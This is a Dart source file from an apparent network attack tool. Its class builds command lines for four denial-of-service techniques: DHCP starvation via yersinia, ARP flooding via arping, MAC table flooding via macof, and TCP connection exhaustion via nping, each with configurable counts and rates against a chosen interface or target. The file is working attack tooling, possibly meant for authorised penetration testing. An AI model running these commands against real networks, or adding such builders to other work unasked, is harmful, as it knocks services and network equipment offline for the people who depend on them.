import 'package:dry_devil/core/result/result.dart';
import 'package:dry_devil/modules/dos/entities/dos_run_config.dart';
import 'package:dry_devil/modules/dos/services/command_builder/dos_argv_support.dart';
import 'package:dry_devil/modules/dos/services/command_builder/i_dos_argv_builder.dart';

/// Builds resource-exhaustion invocations (DHCP, ARP, MAC table and TCP
/// connection table).
final class ResourceExhaustionArgvBuilder implements IDosArgvBuilder {
  const ResourceExhaustionArgvBuilder();

  @override
  Result<List<String>> build(DosRunConfig config) {
    return switch (config.techniqueId) {
      'dhcp_starvation' => _dhcpStarvation(config),
      'arp_flood' => _arpFlood(config),
      'mac_flood' => _macFlood(config),
      'tcp_exhaustion' => _tcpExhaustion(config),
      _ => DosArgvSupport.invalid('technique'),
    };
  }

  Result<List<String>> _dhcpStarvation(DosRunConfig config) {
    final iface = _interface(config);
    if (iface == null) return DosArgvSupport.invalid('interface');

    return Success<List<String>>([
      'yersinia',
      'dhcp',
      '-attack',
      '1',
      '-interface',
      iface,
    ]);
  }

  Result<List<String>> _arpFlood(DosRunConfig config) {
    final iface = _interface(config);
    if (iface == null) return DosArgvSupport.invalid('interface');

    final target = DosArgvSupport.asString(config.target);
    if (target == null || !DosArgvSupport.isHost(target)) {
      return DosArgvSupport.invalid('target');
    }

    final count = DosArgvSupport.intParam(config, 'count', fallback: 100);
    if (!DosArgvSupport.inRange(count, min: 1, max: 100000)) {
      return DosArgvSupport.invalid('count');
    }

    final interval = DosArgvSupport.intParam(config, 'interval', fallback: 1);
    if (!DosArgvSupport.inRange(interval, min: 1, max: 60)) {
      return DosArgvSupport.invalid('interval');
    }

    return Success<List<String>>([
      'arping',
      '-U',
      '-q',
      '-c',
      '$count',
      '-i',
      '$interval',
      '-I',
      iface,
      target,
    ]);
  }

  Result<List<String>> _macFlood(DosRunConfig config) {
    final iface = _interface(config);
    if (iface == null) return DosArgvSupport.invalid('interface');

    final count = DosArgvSupport.intParam(config, 'count', fallback: 1000);
    if (!DosArgvSupport.inRange(count, min: 1, max: 1000000)) {
      return DosArgvSupport.invalid('count');
    }

    return Success<List<String>>(['macof', '-i', iface, '-n', '$count']);
  }

  Result<List<String>> _tcpExhaustion(DosRunConfig config) {
    final target = DosArgvSupport.asString(config.target);
    if (target == null || !DosArgvSupport.isHost(target)) {
      return DosArgvSupport.invalid('target');
    }

    final port = DosArgvSupport.intParam(config, 'port', fallback: 80);
    if (!DosArgvSupport.isPort(port)) {
      return DosArgvSupport.invalid('port');
    }

    final rate = DosArgvSupport.intParam(config, 'rate', fallback: 100);
    if (!DosArgvSupport.inRange(rate, min: 1, max: 1000000)) {
      return DosArgvSupport.invalid('rate');
    }

    final count = DosArgvSupport.intParam(config, 'count', fallback: 100);
    if (!DosArgvSupport.inRange(count, min: 1, max: 1000000)) {
      return DosArgvSupport.invalid('count');
    }

    return Success<List<String>>([
      'nping',
      '--tcp-connect',
      '-p',
      '$port',
      '--rate',
      '$rate',
      '-c',
      '$count',
      target,
    ]);
  }

  String? _interface(DosRunConfig config) {
    final iface = DosArgvSupport.stringParam(config, 'interface');
    if (iface == null || !DosArgvSupport.isInterface(iface)) return null;
    return iface;
  }
}
